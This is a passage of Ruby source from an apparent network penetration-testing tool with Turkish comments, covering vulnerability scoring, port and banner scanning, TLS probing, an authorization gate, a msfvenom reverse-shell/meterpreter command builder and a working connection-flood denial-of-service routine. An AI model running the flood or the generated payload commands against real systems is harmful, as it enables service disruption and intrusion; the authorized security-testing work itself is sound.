        results[:confirmed_replaced_count] = [confirmed_findings.length - added_count, 0].max
      else
        confirmed_findings.each do |finding|
          results[:vulnerabilities] << finding
          results[:findings] << finding
        end
        results[:confirmed_finding_count] = confirmed_findings.length
      end
      results[:cve_matches] = cve_matches
      (Array(results[:vulnerabilities]) + Array(results[:findings])).each do |f|
        next unless f.is_a?(Hash)
        f[:confidence] ||= 'potential'
        f[:target] ||= target_ip
        f[:observed_at] ||= results[:scan_time]
      end
      if cve_engine.nil?
        results[:cve_warning_code] = 'cve_engine_unavailable'
        results[:cve_warning] = 'CVE motoru yüklenemedi; CVE eşleştirmesi yapılmadı. 0 bulgu temiz anlamına gelmez.'
      elsif cve_status[:warning_code].to_s != ''
        results[:cve_warning_code] = cve_status[:warning_code]
        results[:cve_warning] = cve_status[:warning]
      elsif !cve_available
        results[:cve_warning_code] = 'cve_feed_unavailable'
        results[:cve_warning] = 'NVD CVE veri kaynağı (SQLite/JSON) yüklenemedi; CVE eşleştirmesi yapılmadı. 0 bulgu temiz anlamına gelmez.'
      end
      results[:cve_source] = if !cve_available
                               results[:cve_warning_code] == 'sqlite3_unavailable' ? 'unavailable_sqlite3_driver' : 'unavailable_no_feed'
                             elsif cve_status[:storage].to_s == 'sqlite'
                               'offline_nvd_sqlite'
                             else
                               'offline_nvd_feed'
                             end
      results[:cve_confidence] = 'potential'
      scored_vulns = if defined?(NetworkAnalyzer::MonitorScore)
                       NetworkAnalyzer::MonitorScore.vulnerability_summary(results[:vulnerabilities])
                     else
                       # Geriye dönük güvenli varsayım: potential bulgular %25 ağırlıkla sayılır.
                       weights = { 'critical' => 40, 'high' => 22, 'medium' => 10, 'low' => 4, 'info' => 1 }
                       penalty = results[:vulnerabilities].sum do |f|
                         base = weights.fetch((f[:severity] || 'info').to_s.downcase, 1)
                         f[:confidence].to_s.downcase == 'confirmed' ? base : base * 0.25
                       end.round(2)
                       score = [100.0 - penalty, 0.0].max.round(2)
                       counts = { 'critical' => 0, 'high' => 0, 'medium' => 0, 'low' => 0, 'info' => 0 }
                       confirmed_count = 0
                       results[:vulnerabilities].each do |f|
                         sev = (f[:severity] || 'info').to_s.downcase
                         counts[sev] = (counts[sev] || 0) + 1
                         confirmed_count += 1 if f[:confidence].to_s.downcase == 'confirmed'
                       end
                       { counts: counts, total: results[:vulnerabilities].length,
                         confirmed_count: confirmed_count,
                         potential_count: results[:vulnerabilities].length - confirmed_count,
                         penalty: penalty, score: score, threat_score: (100.0 - score).round(2),
                         grade: (score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : score >= 40 ? 'D' : 'F'),
                         numeric_grade: (score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : score >= 40 ? 'D' : 'F'),
                         grade_cap: nil, grade_cap_reason: nil }
                     end
      results[:summary] = (results[:summary] || {}).merge(scored_vulns[:counts]).merge(
        total: results[:vulnerabilities].length,
        confirmed_count: scored_vulns[:confirmed_count],
        potential_count: scored_vulns[:potential_count],
        penalty: scored_vulns[:penalty],
        score: scored_vulns[:score],
        grade: scored_vulns[:grade],
        numeric_grade: scored_vulns[:numeric_grade],
        grade_cap: scored_vulns[:grade_cap],
        grade_cap_reason: scored_vulns[:grade_cap_reason],
        cve_source: results[:cve_source],
        cve_warning_code: results[:cve_warning_code],
        cve_warning: results[:cve_warning]
      )
      security_score = scored_vulns[:score]
      security_grade = scored_vulns[:grade]
      if task_id
        STATE_MUTEX.synchronize { STATE[:vuln_results][task_id] = results }
      end
      if results[:status] == 'completed'
        threat = scored_vulns[:threat_score]
        summary_snapshot = results[:summary].is_a?(Hash) ? results[:summary].dup : {}
        STATE_MUTEX.synchronize do
          STATE[:threat_score] = threat
          STATE[:score_context] = {
            source: 'vuln',
            at: Time.now.utc.iso8601,
            target: results[:target],
            summary: summary_snapshot
          }
        end
        NetworkAnalyzer::DashboardServer.mark_evaluation_completed!(:vuln)
      end
      results[:parameters] ||= {
        target: target_ip, ports: ports || 'standard',
        profile: ports.is_a?(String) ? ports : nil, task_id: task_id
      }.compact
      results[:confidence] ||= if results[:status] == 'completed'
                                 results[:vulnerabilities].any? { |v| v[:confidence].to_s == 'confirmed' } ? 'confirmed' : 'potential'
                               else
                                 'unknown'
                               end
      results[:completed_at] ||= Time.now.utc.iso8601 if results[:status] == 'completed'
      recordable = results[:status] == 'completed' &&
                   (!defined?(NetworkAnalyzer::EvidenceStore) ||
                    NetworkAnalyzer::EvidenceStore.recordable_result?(results))
      STATE_MUTEX.synchronize do
        if recordable
          STATE[:vulnerabilities] << results
          if defined?(NetworkAnalyzer::EvidenceStore)
            NetworkAnalyzer::EvidenceStore.record(
              STATE, section: 'vulnerabilities', target: results[:target],
              status: results[:status], source: 'vuln_scanner', data: results
            )
          end
        end
      end

      unless results[:status] == 'cancelled'
        add_network_event(
          'vuln_scan_complete',
          "Vulnerability scan completed: #{target_ip} - #{results[:vulnerabilities].length} bulgu",
          { task_id: task_id, score: results.dig(:summary, :score) }
        )
      end
      results
    end

    def self.grab_banner(ip, port)
      sock = nil
      ssl = nil
      begin
        if [443, 8443].include?(port)
          tcp = Socket.tcp(ip, port, connect_timeout: 1)
          ctx = OpenSSL::SSL::SSLContext.new
          ctx.verify_mode = OpenSSL::SSL::VERIFY_NONE
          ssl = OpenSSL::SSL::SSLSocket.new(tcp, ctx)
          ssl.connect
          ssl.write("HEAD / HTTP/1.0\r\nHost: #{ip}\r\n\r\n")
          banner = Timeout.timeout(1) { ssl.readpartial(1024) }.to_s.strip
          banner[0..200]
        else
          sock = Socket.tcp(ip, port, connect_timeout: 1)
          sock.write("HEAD / HTTP/1.0\r\n\r\n") if [80, 8080].include?(port)
          sock.write("VERSION\r\n") if [21, 25].include?(port)
          ready = IO.select([sock], nil, nil, 0.3)
          ready ? sock.read_nonblock(1024).to_s.strip[0..200] : ''
        end
      rescue
        nil
      ensure
        ssl.close rescue nil
        sock.close rescue nil
      end
    end

    # Gerçek TLS el sıkışmasından sürüm/cipher/sertifika bilgisi.
    # Zincir doğrulaması yapılmadığı için bunu açıkça raporluyoruz.
    def self.tls_probe(host, port)
      sock = nil
      ssl  = nil
      begin
        sock = Socket.tcp(host, port, connect_timeout: 3)
        ctx  = OpenSSL::SSL::SSLContext.new
        ctx.verify_mode = OpenSSL::SSL::VERIFY_NONE
        ssl  = OpenSSL::SSL::SSLSocket.new(sock, ctx)
        ssl.hostname = host
        Timeout.timeout(5) { ssl.connect }
        cert = ssl.peer_cert
        now  = Time.now
        {
          tls_version: ssl.ssl_version,
          cipher: (ssl.cipher ? ssl.cipher[0] : nil),
          cert_subject: cert ? safe_text(cert.subject.to_s, 200) : nil,
          cert_issuer: cert ? safe_text(cert.issuer.to_s, 200) : nil,
          cert_time_valid: cert ? (cert.not_before <= now && now <= cert.not_after) : nil,
          cert_not_after: (cert&.not_after&.iso8601),
          cert_chain_verified: false,
          note: 'Sertifika zinciri doğrulanmadı; yalnızca görüşülen TLS sürümü ve sertifika alanları gerçektir.'
        }
      rescue => e
        { tls_version: nil, cert_chain_verified: false, error: safe_text(e.message, 200) }
      ensure
        ssl&.close rescue nil
        sock&.close rescue nil
      end
    end

    def self.check_service_vulns(port, banner)
      vulns = []
      
      # Basit signature-based detection
      case port
      when 21
        vulns << { name: 'FTP Anonymous Login', cve: 'CVE-1999-0497', risk: 'medium' } if banner && banner.downcase.include?('ftp')
      when 22
        vulns << { name: 'SSH Version Detection', cve: nil, risk: 'info' } if banner
      when 23
        vulns << { name: 'Telnet Cleartext', cve: 'CVE-1999-0619', risk: 'high' }
      when 445
        vulns << { name: 'SMB Open', cve: nil, risk: 'medium' }
      when 3389
        vulns << { name: 'RDP Exposed', cve: nil, risk: 'high' }
      end
      
      # Banner-based checks
      if banner
        vulns << { name: 'Outdated Software', cve: nil, risk: 'medium' } if banner =~ /(Apache\/1\.|nginx\/0\.|OpenSSH_4\.|OpenSSL\/0\.9)/
      end
      
      vulns
    end

    PAYLOAD_MODULES = {
      'reverse_tcp' => 'windows/shell/reverse_tcp',
      'bind_tcp'    => 'windows/shell/bind_tcp',
      'meterpreter' => 'windows/x64/meterpreter/reverse_tcp'
    }.freeze

    # Bu bölüm dosya/shellcode ÜRETMEZ. Yalnızca yetkili ortamda çalıştırılacak
    # gerçek msfvenom komutunu döndürür. Sahte bayt dizileri kaldırıldı.
    def self.generate_payload(payload_type, options = {})
      type = safe_text(payload_type, 40)
      mod  = PAYLOAD_MODULES[type] || PAYLOAD_MODULES['reverse_tcp']
      lhost = safe_text((options[:lhost] || options['lhost']).to_s, 100).strip
      lhost = '127.0.0.1' if lhost.empty?
      lport = (options[:lport] || options['lport'] || 4444).to_i
      lport = 4444 unless lport.between?(1, 65_535)
      platform = safe_text((options[:platform] || options['platform'] || 'windows').to_s, 40)
      arch     = safe_text((options[:arch] || options['arch'] || 'x64').to_s, 20)
      file     = safe_text((options[:file] || options['file']).to_s, 120)

      given = safe_text((options[:command] || options['command']).to_s, 600).strip
      fmt_flag = platform.downcase == 'linux' ? '-f elf' : (platform.downcase == 'macos' ? '-f macho' : '-f exe')
      cmd = if !given.empty?
              given
            elsif type == 'bind_tcp'
              "msfvenom -p #{mod} LPORT=#{lport} #{fmt_flag}" + (file.empty? ? '' : " -o #{file}")
            else
              "msfvenom -p #{mod} LHOST=#{lhost} LPORT=#{lport} #{fmt_flag}" + (file.empty? ? '' : " -o #{file}")
            end

      result = {
        mode: 'command_only', type: type, payload: mod, platform: platform, arch: arch,
        lhost: (type == 'bind_tcp' ? nil : lhost), lport: lport,
        output_file: file.empty? ? nil : file, command: cmd,
        artifact: nil, generated: false,
        note: 'Bu bölüm yalnızca gerçek msfvenom komutunu üretir; dosya oluşturmaz, indirmez veya çalıştırmaz. Yetkili ortamda msfvenom ile çalıştırın.'
      }
      STATE_MUTEX.synchronize { STATE[:payloads] << result }
      STATE_MUTEX.synchronize { STATE[:payloads].shift while STATE[:payloads].length > 200 }
      result
    end

    # ── Auxiliary yetki/onay kapısı ──────────────────────────────────────
    # Tüm Aux modülleri (özellikle dos_synflood) DDoS/Flood ile aynı
    # consent=true + authorized=true + AuthzScope kapısından geçer.
    AUX_MODULE_ALIASES = {
      'scanner_port' => :scanner_port, 'port' => :scanner_port,
      'scanner_smb' => :scanner_smb, 'smb' => :scanner_smb,
      'scanner_ssh' => :scanner_ssh, 'ssh' => :scanner_ssh,
      'dos_synflood' => :dos_synflood, 'dos' => :dos_synflood, 'synflood' => :dos_synflood,
      'gather_dns' => :gather_dns, 'dns' => :gather_dns,
      'vuln' => :vuln
    }.freeze

    AUX_MODULE_ACTIONS = {
      scanner_port: 'scan', scanner_smb: 'scan', scanner_ssh: 'scan',
      gather_dns: 'scan', dos_synflood: 'flood', vuln: 'vuln'
    }.freeze

    def self.normalize_auxiliary_module(value, fallback: nil)
      key = value.to_s.strip.downcase
      return fallback if key.empty?
      AUX_MODULE_ALIASES.fetch(key, fallback)
    end

    def self.auxiliary_action_for(module_name)
      canonical = normalize_auxiliary_module(module_name)
      AUX_MODULE_ACTIONS.fetch(canonical, 'scan')
    end

    def self.consent_values?(consent, authorized)
      truthy = lambda do |v|
        v = v.strip.downcase if v.is_a?(String)
        [true, 1, '1', 'true', 'yes', 'on', 'evet'].include?(v)
      end
      truthy.call(consent) && truthy.call(authorized)
    end

    # Fail-closed: onay yoksa veya kapsam dışıysa thread/paket aktivitesi yok.
    def self.auxiliary_authorization(module_name, target, consent: nil, authorized: nil)
      canonical = normalize_auxiliary_module(module_name)
      action = AUX_MODULE_ACTIONS.fetch(canonical, 'scan')
      base = { module: canonical || module_name.to_s, target: target.to_s,
               action: action, simulated: false }
      unless consent_values?(consent, authorized)
        return base.merge(ok: false, status: 'denied', reason: 'consent_required',
                          error: 'consent_required',
                          detail: 'consent=true ve authorized=true zorunludur')
      end
      unless defined?(NetworkAnalyzer::AuthzScope)
        return base.merge(ok: false, status: 'denied', reason: 'target_out_of_scope',
                          error: 'target_out_of_scope', detail: 'authz_scope_unavailable')
      end
      allowed, info = NetworkAnalyzer::AuthzScope.authorized?(target.to_s, action)
      unless allowed
        return base.merge(ok: false, status: 'denied', reason: 'target_out_of_scope',
                          error: 'target_out_of_scope', detail: info)
      end
      base.merge(ok: true, status: 'allowed', scope: info)
    rescue StandardError => e
      base.merge(ok: false, status: 'denied', reason: 'target_out_of_scope',
                 error: 'target_out_of_scope',
                 detail: "scope_error: #{e.class}: #{e.message.to_s[0, 120]}")
    end

    def self.with_auxiliary_authorization(gate)
      previous = Thread.current[:netanalyzer_aux_authorization]
      Thread.current[:netanalyzer_aux_authorization] = gate
      yield
    ensure
      Thread.current[:netanalyzer_aux_authorization] = previous
    end

    def self.audit_gate_attempt(action:, target:, result:, task_id: nil)
      return unless defined?(NetworkAnalyzer::AuthzScope)
      NetworkAnalyzer::AuthzScope.audit_action(
        action: action, target: target.to_s, task_id: task_id, result: result
      )
    rescue StandardError
      nil
    end

    def self.run_auxiliary(module_name, target, options = {})
      options = {} unless options.is_a?(Hash)
      opt = lambda { |key| options.key?(key) ? options[key] : options[key.to_s] }
      task_id = opt.call(:task_id)
      started = Time.now.to_f
      canonical = normalize_auxiliary_module(module_name)
      results = {
        module: canonical || module_name, target: target, task_id: task_id,
        status: 'running', data: [], start_time: started
      }

      consent_value = opt.call(:consent)
      authorized_value = opt.call(:authorized)
      gate = auxiliary_authorization(canonical || module_name, target,
                                     consent: consent_value, authorized: authorized_value)
      unless gate[:ok]
        results[:status] = 'denied'
        results[:reason] = gate[:reason]
        results[:error] = gate[:error]
        results[:detail] = gate[:detail]
        results[:simulated] = false
        results[:consent_required] = true if gate[:reason] == 'consent_required'
        results[:end_time] = Time.now.to_f
        results[:duration] = (results[:end_time] - started).round(3)
        audit_gate_attempt(
          action: 'auxiliary_run', target: target, task_id: task_id,
          result: { status: 'denied', reason: gate[:reason], module: canonical.to_s,
                    action: gate[:action] }
        )
        return results
      end

      if task_id && scan_cancelled?(task_id)
        return results.merge(status: 'cancelled', end_time: Time.now.to_f, duration: 0.0)
      end

      case canonical
      when :scanner_port
        results[:data] = port_scan(target, opt.call(:ports) || (1..1000), task_id, opt.call(:threads))
      when :scanner_smb
        results[:data] = smb_scan(target)
      when :scanner_ssh
        results[:data] = ssh_enum(target)
      when :dos_synflood
        # syn_flood eski 4 argümanlı imzasını korur; yetki bağlamı thread-local
        # olarak taşınır, doğrudan çağrıda ise syn_flood kendi kapısını uygular.
        flood_result = with_auxiliary_authorization(gate) do
          syn_flood(target, opt.call(:port) || 80, opt.call(:duration) || 10, task_id)
        end
        results[:data] = flood_result
        if flood_result.is_a?(Hash) && flood_result[:status] == 'denied'
          results[:status] = 'denied'
          results[:reason] = flood_result[:reason]
          results[:error] = flood_result[:error]
          results[:detail] = flood_result[:detail]
          results[:end_time] = Time.now.to_f
          results[:duration] = (results[:end_time] - started).round(3)
          return results
        end
      when :gather_dns
        results[:data] = dns_enum(target)
      else
        results[:data] = [{ error: safe_text("Unknown module: #{module_name}", 200) }]
      end

      results[:status] = (task_id && scan_cancelled?(task_id)) ? 'cancelled' : 'completed'
      results[:end_time] = Time.now.to_f
      results[:duration] = (results[:end_time] - started).round(3)
      results[:parameters] = {
        module: results[:module], target: target,
        port: opt.call(:port), ports: opt.call(:ports),
        duration: opt.call(:duration), threads: opt.call(:threads)
      }.compact
      results[:confidence] = if results[:status] != 'completed'
                               'unknown'
                             elsif results[:data].is_a?(Hash) && results[:data].key?(:packets_sent)
                               results[:data][:packets_sent].to_i.positive? ? 'confirmed' : 'unknown'
                             else
                               'confirmed'
                             end
      results[:completed_at] = Time.now.utc.iso8601 if results[:status] == 'completed'
      STATE_MUTEX.synchronize do
        STATE[:auxiliary_results][task_id.to_s] = results if task_id
        if defined?(NetworkAnalyzer::EvidenceStore) &&
           NetworkAnalyzer::EvidenceStore.recordable_result?(results)
          NetworkAnalyzer::EvidenceStore.record(
            STATE, section: 'auxiliary', target: target, status: results[:status],
            source: canonical ? "auxiliary/#{canonical}" : 'auxiliary',
            data: results
          )
        end
      end
      results
    end

    # "22,80,443", "1-1024", [22, 80] veya 1..1024 biçimlerini kabul et
    def self.parse_ports(value, fallback = (1..1000))
      raw = value.nil? || value.to_s.strip.empty? ? fallback : value
      parts = case raw
              when Range then [raw]
              when Array then raw.flat_map { |v| v.is_a?(Range) ? [v] : v.to_s.split(',') }
              else raw.to_s.split(',')
              end

      list = []
      parts.each do |part|
        if part.is_a?(Range)
          a = [part.begin.to_i, 1].max
          b = [part.end.to_i, 65535].min
          list.concat((a..b).to_a) if a <= b
          next
        end
        s = part.to_s.strip
        next if s.empty?
        if (m = s.match(/\A(\d+)\s*-\s*(\d+)\z/))
          a = m[1].to_i
          b = m[2].to_i
          a, b = b, a if a > b
          a = [a, 1].max
          b = [b, 65535].min
          list.concat((a..b).to_a) if a <= b
        elsif s.match?(/\A\d+\z/)
          p = s.to_i
          list << p if p.between?(1, 65_535)
        end
      end
      list = fallback.to_a if list.empty?
      list.map(&:to_i).select { |p| p.between?(1, 65_535) }.uniq.sort
    end

    def self.port_scan(target, ports, task_id = nil, threads = 40)
      threads = 40 if threads.nil?
      ports = parse_ports(ports)
      open_ports = []
      queue = Queue.new
      ports.each { |p| queue << p }

      scanned = 0
      mutex = Mutex.new
      workers = [[[threads.to_i, 1].max, 100].min, ports.length].min

      worker_threads = workers.times.map do
        Thread.new do
          loop do
            break if task_id && scan_cancelled?(task_id)
            port = begin
              queue.pop(true)
            rescue ThreadError
              break
            end

            begin
              Socket.tcp(target, port, connect_timeout: 0.3) { |sock| sock.close }
              found = { port: port, service: guess_service(port) }
              mutex.synchronize { open_ports << found }
              broadcast('aux_port_found', { task_id: task_id, target: target, port: port, service: found[:service] })
            rescue
              # kapalı/filtrelenmiş
            ensure
              n = mutex.synchronize { scanned += 1 }
              if task_id
                pct = ports.empty? ? 100 : (n.to_f / ports.length * 100).round
                st = STATE_MUTEX.synchronize do
                  entry = STATE[:active_scans][task_id]
                  entry[:scanned] = n if entry
                  entry
                end
                if st && (n % 5 == 0 || n == ports.length)
                  broadcast('aux_progress', {
                    task_id: task_id, target: target, scanned: n,
                    total: ports.length, progress: pct, current_port: port
                  })
                end
              end
            end
          end
        end
      end
      worker_threads.each(&:join)

      open_ports.sort_by { |r| r[:port] }
    end

    # İptal edilebilir async port taraması
    def self.portscan_scan(target, ports)
      scan_id = SecureRandom.hex(8)
      results = {
        target: target, ports: [], open_ports: [], duration: 0,
        status: 'running', start_time: Time.now.to_s, total: ports.length
      }
      STATE_MUTEX.synchronize do
        STATE[:portscan_results][scan_id] = results
        STATE[:active_scans][scan_id] = { status: 'running', tool: 'portscan', target: target, scanned: 0 }
      end

      Thread.new do
        start = Time.now
        ports.each do |port|
          cancelled = STATE_MUTEX.synchronize { STATE[:active_scans].dig(scan_id, :cancel) }
          break if cancelled

          begin
            Socket.tcp(target, port, connect_timeout: 0.5) { |sock| sock.close }
            service = guess_service(port)
            STATE_MUTEX.synchronize do
              results[:ports] << { port: port, status: 'open', service: service }
              results[:open_ports] << { port: port, service: service }
            end
            broadcast('portscan_port_found', { scan_id: scan_id, port: port, service: service })
          rescue Timeout::Error
            STATE_MUTEX.synchronize { results[:ports] << { port: port, status: 'filtered' } }
          rescue
            STATE_MUTEX.synchronize { results[:ports] << { port: port, status: 'closed' } }
          ensure
            n = STATE_MUTEX.synchronize do
              st = STATE[:active_scans][scan_id]
              st ? st[:scanned] = (st[:scanned] || 0) + 1 : nil
            end
            if n
              pct = ports.empty? ? 100 : (n.to_f / ports.length * 100).round
              broadcast('portscan_progress', {
                scan_id: scan_id, scanned: n, total: ports.length,
                progress: pct, current_port: port
              })
            end
          end
        end

        cancelled = STATE_MUTEX.synchronize do
          st = STATE[:active_scans][scan_id]
          st ? (st[:cancel] || st[:status] == 'cancelled') : false
        end
        results[:status] = cancelled ? 'cancelled' : 'completed'
        results[:duration] = (Time.now - start).round(2)
        STATE_MUTEX.synchronize { STATE[:active_scans].delete(scan_id) }
        NetworkAnalyzer::DashboardServer.mark_evaluation_completed!(:portscan) unless cancelled
        broadcast('portscan_complete', { scan_id: scan_id, results: results })
        broadcast('task_done', { task_id: scan_id })
      end

      scan_id
    end

    def self.cancel_portscan(scan_id)
      ok = STATE_MUTEX.synchronize do
        st = STATE[:active_scans][scan_id]
        if st && st[:tool] == 'portscan'
          st[:cancel] = true
          st[:status] = 'cancelling'
          true
        else
          false
        end
      end
      broadcast('portscan_cancelled', { scan_id: scan_id }) if ok
      ok
    end

    # OS kaynaklı hata/banner metinlerini JSON için güvenli UTF-8'e çevir.
    # Geçerli Türkçe UTF-8 korunur; bozuk IBM857/Windows-1254 metinleri dönüştürülür.
    def self.safe_text(value, max = 300)
      raw = value.to_s.dup
      s = raw

      unless raw.encoding == Encoding::UTF_8 && raw.valid_encoding?
        converted = nil
        ['Windows-1254', 'IBM857', 'ISO-8859-9'].each do |enc|
          begin
            candidate = raw.dup.force_encoding(Encoding.find(enc))
            next unless candidate.valid_encoding?
            candidate = candidate.encode(Encoding::UTF_8)
            if candidate.valid_encoding?
              converted = candidate
              break
            end
          rescue
          end
        end
        s = converted || raw.dup.force_encoding(Encoding::UTF_8).scrub('?')
      end

      s = s.to_s.gsub(/[\x00-\x08\x0B\x0C\x0E-\x1F]/, ' ')
      s[0, max].to_s
    rescue
      raw.to_s.force_encoding(Encoding::UTF_8).scrub('?')[0, max].to_s
    end

    # Basit TCP probe — platformlar arası güvenli (Socket.tcp connect_timeout)
    def self.probe_tcp(ip, port, payload = nil, timeout = 0.7)
      sock = nil
      begin
        sock = Socket.tcp(ip, port, connect_timeout: timeout)
        sock.write(payload) if payload
        ready = IO.select([sock], nil, nil, timeout)
        banner = ready ? sock.read_nonblock(2048).to_s.strip : ''
        { state: 'open', banner: safe_text(banner, 300) }
      rescue Errno::ECONNREFUSED, Errno::ETIMEDOUT, SocketError, IOError
        { state: 'closed', banner: '' }
      rescue => e
        { state: 'filtered', banner: safe_text(e.message, 120) }
      ensure
        sock.close rescue nil
      end
    end

    def self.smb_scan(target)
      [139, 445].map do |port|
        probe = probe_tcp(target, port, nil, 0.7)
        {
          port: port,
          service: 'SMB/NetBIOS',
          state: probe[:state],
          banner: probe[:banner],
          note: probe[:state] == 'open' ? 'Port açık; paylaşım/oturum ayrıca doğrulanmalı' : 'Erişilemedi'
        }
      end
    end

    def self.ssh_enum(target)
      probe = probe_tcp(target, 22, nil, 0.8)
      version = probe[:banner][/SSH-\d+(?:\.\d+)?-[^\s\r\n]+/, 0]
      [{
        port: 22,
        service: 'SSH',
        state: probe[:state],
        version: version,
        banner: probe[:banner],
        note: version ? 'Banner alındı' : (probe[:state] == 'open' ? 'Banner alınamadı' : 'Erişilemedi')
      }]
    end

    def self.syn_flood(target, port, duration, task_id = nil, consent: nil, authorized: nil)
      gate = if consent.nil? && authorized.nil?
               ctx = Thread.current[:netanalyzer_aux_authorization]
               if ctx.is_a?(Hash) && ctx[:ok] && ctx[:action] == 'flood' &&
                  ctx[:target].to_s == target.to_s
                 ctx
               else
                 auxiliary_authorization(:dos_synflood, target)
               end
             else
               auxiliary_authorization(:dos_synflood, target, consent: consent, authorized: authorized)
             end
      unless gate[:ok]
        audit_gate_attempt(
          action: 'auxiliary_run', target: target, task_id: task_id,
          result: { status: 'denied', reason: gate[:reason], module: 'dos_synflood', action: 'flood' }
        )
        return { packets_sent: 0, duration: 0, status: 'denied', reason: gate[:reason],
                 error: gate[:error], detail: gate[:detail], simulated: false,
                 consent_required: gate[:reason] == 'consent_required' }
      end
      count = 0
      start = Time.now
      while Time.now - start < duration && !(task_id && scan_cancelled?(task_id))
        begin
          sock = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
          begin
            sockaddr = Socket.pack_sockaddr_in(port, target)
            sock.connect_nonblock(sockaddr)
          rescue Errno::EINPROGRESS, IO::WaitWritable
            # non-blocking bağlantı, beklenen durum
          rescue Errno::ECONNREFUSED, Errno::ETIMEDOUT
            # hedef reddetti ya da timeout, sayaca ekle
          end
          count += 1
        rescue => e
          # Platforma özgü socket hatası - devam et
        ensure
          sock.close rescue nil
        end
        sleep 0.001
      end
      { packets_sent: count, duration: duration }
    end

    # Flood işi iptal edildi mi? (active_scans kaydı ve iş kaydı birlikte kontrol edilir)
    def self.flood_job_cancelled?(job_id)
      return false if job_id.nil?
      key = job_id.to_s
      state_cancelled = STATE_MUTEX.synchronize do
        st = STATE[:active_scans][key]
        !!(st && (st[:cancel] || st[:status] == 'cancelled' || st[:status] == 'cancelling'))
      end
      return true if state_cancelled
      FLOOD_JOBS_MUTEX.synchronize do
        entry = FLOOD_JOBS[key]
        !!(entry && (entry[:cancel] || entry[:force_cancel]))
      end
    end

    # Flood işini tek seferde sonlandırır; ensure ve emergency-stop aynı anda
    # çağırsa bile yalnızca bir kez durum/STATE/broadcast üretir.
    def self.finalize_flood_job(job_id, results, entry, force_cancelled: false)
      unless entry.nil?
        claimed = FLOOD_JOBS_MUTEX.synchronize do
          if entry[:finalized]
            false
          else
            entry[:finalized] = true
            entry[:force_cancel] = true if force_cancelled
            FLOOD_JOBS.delete(entry[:job_id].to_s)
            true
          end
        end
        return results unless claimed
      end

      cancelled = !!force_cancelled || !!(entry && (entry[:force_cancel] || entry[:cancel])) ||
                  results[:status] == 'cancelled' ||
                  (job_id && flood_job_cancelled?(job_id))
      results[:status] = 'cancelled' if cancelled
      if results[:status].nil? || results[:status] == 'running'
        results[:status] = results[:error] ? 'error' : 'completed'
      end
      end_time = Time.now.to_f
      results[:end_time] = end_time
      duration_start = results[:run_started] || results[:start_time] || end_time
      elapsed = [end_time - duration_start.to_f, 0.0].max
      results[:duration_actual] = elapsed.round(3)
      results[:req_per_sec] = elapsed.positive? ? (results[:packets_sent].to_i / elapsed).round : 0
      results[:parameters] ||= {
        type: results[:type], duration: results[:duration],
        intensity: results[:intensity], port: results[:port],
        dns_domain: results[:dns_domain]
      }.compact
      results[:confidence] ||= if results[:status] == 'completed'
                                 results[:target_reachability_after] ? 'confirmed' : 'potential'
                               else
                                 'unknown'
                               end
      results[:completed_at] ||= Time.now.utc.iso8601 if results[:status] == 'completed'
      STATE_MUTEX.synchronize do
        STATE[:flood_tests][job_id.to_s] = results if job_id
        STATE[:flood_tests][results[:target]] = results
        STATE[:active_scans].delete(job_id.to_s) if job_id
        if defined?(NetworkAnalyzer::EvidenceStore) &&
           NetworkAnalyzer::EvidenceStore.recordable_result?(results)
          NetworkAnalyzer::EvidenceStore.record(
            STATE, section: 'tests', target: results[:target], status: results[:status],
            source: 'flood', data: results
          )
        end
      end
      if results[:status] == 'cancelled'
        broadcast('flood_cancelled', results)
      else
        broadcast('flood_complete', results)
      end
      broadcast('task_done', { task_id: job_id }) if job_id
      results
    end

    # Tüm çalışan flood işlerini iptal eder, sınırlı süre bekler ve gerekirse
    # kalan iplikleri force-kill eder. Gerçek durdurulmuş iplik sayısını döner.
    def self.emergency_stop_flood_jobs(wait_sec: FLOOD_EMERGENCY_WAIT_SEC)
      started = flood_monotonic
      captured = []
      FLOOD_JOBS_MUTEX.synchronize do
        FLOOD_JOBS.each_value do |entry|
          next if entry[:finalized]
          thread = entry[:thread]
          entry[:cancel] = true
          captured << { entry: entry, thread: thread, alive_before: !!(thread && thread.alive?) }
        end
      end
      unless captured.empty?
        STATE_MUTEX.synchronize do
          captured.each do |item|
            key = item[:entry][:job_id].to_s
            st = STATE[:active_scans][key]
            if st && (st[:tool].nil? || st[:tool] == 'flood')
              st[:cancel] = true
              st[:status] = 'cancelling' if st[:tool] == 'flood'
            end
          end
        end
      end

      deadline = started + wait_sec.to_f
      captured.each do |item|
        thread = item[:thread]
        next unless thread && thread.alive?
        remaining = deadline - flood_monotonic
        break if remaining <= 0
        thread.join(remaining)
      end

      stragglers = captured.select do |item|
        thread = item[:thread]
        !item[:entry][:finalized] || (thread && thread.alive?)
      end
      stragglers.each do |item|
        FLOOD_JOBS_MUTEX.synchronize do
          item[:entry][:force_cancel] = true unless item[:entry][:finalized]
        end
        thread = item[:thread]
        thread.kill if thread && thread.alive?
      end
      force_deadline = flood_monotonic + FLOOD_EMERGENCY_FORCE_WAIT_SEC
      stragglers.each do |item|
        thread = item[:thread]
        next unless thread && thread.alive?
        remaining = force_deadline - flood_monotonic
        break if remaining <= 0
        thread.join(remaining)
      end
      stragglers.each do |item|
        next if item[:entry][:finalized]
        finalize_flood_job(item[:entry][:job_id], item[:entry][:results], item[:entry], force_cancelled: true)
      end

      stopped_items = captured.reject do |item|
        thread = item[:thread]
        thread && thread.alive?
      end
      remaining = captured.length - stopped_items.length
      stopped_threads = stopped_items.count { |item| item[:alive_before] }
      elapsed = (flood_monotonic - started).round(3)
      {
        status: remaining.zero? ? 'stopped' : 'stop_timeout',
        stopped: stopped_items.map { |item| item[:entry][:job_id] },
        count: stopped_threads,
        workers_stopped: stopped_threads,
        remaining: remaining,
        elapsed_sec: elapsed,
        simulated: false
      }
    end

    # Tek bir flood işini iptal eder, sınırlı süre bekler, gerekirse force-kill
    # eder ve gerçekten durdurulmuş iş parçacığı sayısını döner.
    def self.stop_flood_job(job_id, wait_sec: FLOOD_EMERGENCY_WAIT_SEC)
      started = flood_monotonic
      key = job_id.to_s
      entry = FLOOD_JOBS_MUTEX.synchronize { FLOOD_JOBS[key] }
      unless entry
        return { status: 'not_found', task_id: key, stopped: [], count: 0,
                 remaining: 0, elapsed_sec: 0.0, simulated: false }
      end
      thread = entry[:thread]
      alive_before = !!(thread && thread.alive?)
      FLOOD_JOBS_MUTEX.synchronize { entry[:cancel] = true }
      STATE_MUTEX.synchronize do
        st = STATE[:active_scans][key]
        if st && (st[:tool].nil? || st[:tool] == 'flood')
